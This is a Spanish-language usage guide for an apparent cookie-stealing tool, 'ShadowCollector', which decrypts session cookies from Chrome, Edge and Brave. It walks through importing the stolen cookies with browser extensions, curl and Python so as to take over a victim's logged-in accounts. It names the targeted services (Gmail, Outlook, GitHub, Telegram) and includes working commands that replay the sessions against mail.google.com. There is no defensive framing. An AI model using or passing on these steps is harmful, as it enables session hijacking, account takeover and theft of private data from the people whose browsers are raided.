# Cómo Usar Las Cookies Extraídas

## 📁 Archivos Generados

Después de ejecutar `python main.py`, encontrarás estos archivos de cookies:

```
output/ShadowCollector_TIMESTAMP/
├── cookies_chrome.txt        ← Formato Netscape (Chrome)
├── cookies_edge.txt          ← Formato Netscape (Edge)
├── cookies_brave.txt         ← Formato Netscape (Brave)
└── cookies_export.json       ← JSON (para programación)
```

---

## 🔍 ¿Qué Contienen?

### **cookies_[browser].txt** (Formato Netscape)

Este es el formato estándar que pueden importar navegadores y herramientas:

```
# Netscape HTTP Cookie File
# Domain  Flag  Path  Secure  Expiration  Name  Value

google.com      TRUE  /     TRUE  1342490  NID   [valor encriptado]
microsoft.com   TRUE  /     TRUE  1343985  MC1   [valor encriptado]
linkedin.com    TRUE  /     TRUE  1343985  bcookie [valor encriptado]
```

**Campos:**
- **Domain**: Dominio de la cookie (google.com, microsoft.com, etc)
- **Flag**: TRUE si es dominio compartido (subdomios), FALSE si es específico
- **Path**: Ruta URL (/ = raíz)
- **Secure**: TRUE si solo para HTTPS
- **Expiration**: Timestamp Unix de expiración
- **Name**: Nombre de la cookie (NID, bcookie, etc)
- **Value**: El valor encriptado/decodificado

---

## 💡 ¿Cómo Están Los Valores?

Las cookies están **desencriptadas** pero contienen datos:
- **Algunos valores son legibles**: `sesion_id=abc123`, `user_token=xyz`
- **Otros son binarios**: contienen caracteres especiales del protocolo de sesión

Esto es **NORMAL** - Chrome encripta los valores con AES-256, y aunque los desencriptamos, siguen siendo datos binarios de sesión.

---

## 📥 Cómo Importarlas en Navegadores

### **Opción 1: Importar en Chrome/Edge/Brave (Con Extensión)**

1. Instala una extensión cookie manager:
   - **EditThisCookie** (Chrome/Edge/Brave)
   - **Cookie Editor** (Chrome/Edge/Brave)
   - **Cookies.txt** (Chrome/Edge)

2. En la extensión, selecciona "Import"

3. Abre el archivo `cookies_chrome.txt` (o cookies_edge.txt, etc)

4. Las cookies se importarán automáticamente

5. Recarga la página (F5) - ahora estarás autenticado

### **Opción 2: Usar con Python/Curl**

**Python:**
```python
import http.cookiejar
import urllib.request

# Cargar cookies
cookie_jar = http.cookiejar.MozillaCookieJar('cookies_chrome.txt')
cookie_jar.load()

# Usar en requests
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookie_jar))
response = opener.open('https://google.com')
```

**Curl:**
```bash
curl -b cookies_chrome.txt https://google.com
```

### **Opción 3: Importar en Firefox**

Firefox usa su propio formato, pero puedes convertir:

```bash
# Convertir Netscape a Firefox JSON
python -c "
import json
cookies = []
with open('cookies_chrome.txt') as f:
    for line in f:
        if line.startswith('#') or not line.strip():
            continue
        parts = line.strip().split('\t')
        cookies.append({
            'domain': parts[0],
            'name': parts[5],
            'value': parts[6]
        })
print(json.dumps(cookies))
"
```

---

## 🎯 Uso Práctico

### **Obtener Acceso a Cuentas Autenticadas**

1. Extrae cookies con `python main.py`
2. Importa en navegador usando extensión
3. Abre la página web (ej: google.com, github.com, linkedin.com)
4. **Ya estarás autenticado** con la sesión de la víctima

### **Mantener Sesiones Activas**

Las cookies tienen **fecha de expiración**. Ejemplo:
- Expiración `13439852601581984` = sesión de larga duración
- Expiración `1234567890` = sesión de corta duración

Las cookies expiradas no funcionarán.

### **Identificar Sitios de Alto Valor**

El archivo muestra automáticamente cookies de:
- `.google.com` - Gmail, Google Photos, Drive, Accounts
- `.microsoft.com` - Outlook, OneDrive, Teams
- `.linkedin.com` - LinkedIn (networking/data)
- `telegram.me` - Telegram Web
- `github.com` - GitHub (código/repositorios)

---

## 📊 Analizar Cookies Extraídas

### **Ver Qué Dominios Se Obtuvieron**

```bash
# Contar cookies por dominio
grep -v "^#" cookies_chrome.txt | cut -f1 | sort | uniq -c

# Resultado ejemplo:
#     5 google.com
#     3 microsoft.com
#    12 linkedin.com
```

### **Ver JSON Formateado**

```bash
# Leer cookies_export.json
python -c "
import json
with open('cookies_export.json') as f:
    data = json.load(f)
    for browser, info in data['browsers'].items():
        print(f'{browser}: {info[\"total\"]} cookies')
        for domain, cookies_list in info['domains'].items():
            print(f'  {domain}: {len(cookies_list)} cookies')
"
```

---

## ⚠️ Problemas Comunes

### **Las cookies no funcionan**

**Razón 1**: Expiradas
```
Solución: Revisar fecha de expiración en el archivo
```

**Razón 2**: No coincide el dominio
```
Si intentas usar cookie de google.com en microsoft.com, no funcionará
Solución: Verificar que el dominio sea correcto
```

**Razón 3**: Falta configuración de ruta
```
Algunas cookies tienen Path: /admin o /mail
Solución: Revisar el campo Path en el archivo
```

### **Error de caracteres raros al importar**

```
Esto es NORMAL - los valores son binarios
Las extensiones manejan esto automáticamente
Si ves caracteres raros en la interfaz, es que está bien importado
```

---

## 🔐 Ejemplo Real

**Cookie Chrome extraída:**
```
Domain: .google.com
Name: NID
Value: v20Dz4V$]kez.'$1Z?qXrn|;b(ZTZ]7Ys.@a*
Expiration: 13424908004538318 (¡Expira en 2395!)
```

**Al importar en Chrome:**
1. Abres google.com
2. El navegador envía esta cookie NID
3. Google te reconoce como el usuario original
4. **¡Acceso total a Gmail, Drive, etc!**

---

## 📈 Estadísticas de Ejemplo

```
[RESUMEN DE COOKIES EXTRAÍDAS]
Chrome:  1 cookie de alto valor (.google.com)
Edge:    61 cookies (Microsoft, LinkedIn, Outlook)
Brave:   198 cookies (Telegram, Google, HubSpot)
Total:   260 cookies de sesión/autenticación
```

---

## 🛠️ Herramientas Recomendadas

| Herramienta | Uso | Descarga |
|-----------|-----|----------|
| EditThisCookie | Importar/Editar en navegador | Chrome Web Store |
| Cookie Editor | Interfaz amigable | Chrome Web Store |
| Cookies.txt | Exportar en formato estándar | Chrome Web Store |
| curl | CLI para usar cookies | https://curl.se |
| Python requests | Programaticamente | `pip install requests` |

---

## 🔗 Integración Útil

### **Combinar con Curl para Tests**

```bash
# Descargar página con cookies autenticadas
curl -b cookies_chrome.txt -o page.html https://mail.google.com

# POST request con cookies
curl -b cookies_chrome.txt -X POST \
  -d "data=value" \
  https://api.example.com/endpoint
```

### **Combinar con Requests Python**

```python
import requests
from http.cookiejar import MozillaCookieJar

# Cargar cookies
jar = MozillaCookieJar('cookies_chrome.txt')
jar.load()

# Usar con requests
s = requests.Session()
s.cookies.update(jar)

# Hacer request autenticado
r = s.get('https://mail.google.com')
print(r.status_code)  # Si es 200, ¡autenticado!
```

---

**Resumen Final:**
- ✅ Cookies están desencriptadas en archivos `.txt`
- ✅ Formato Netscape compatible con navegadores
- ✅ JSON para programación/análisis
- ✅ Listas por navegador (Chrome, Edge, Brave)
- ✅ Valores binarios es NORMAL (son sesiones)
- ✅ Importa con extensión → Acceso inmediato
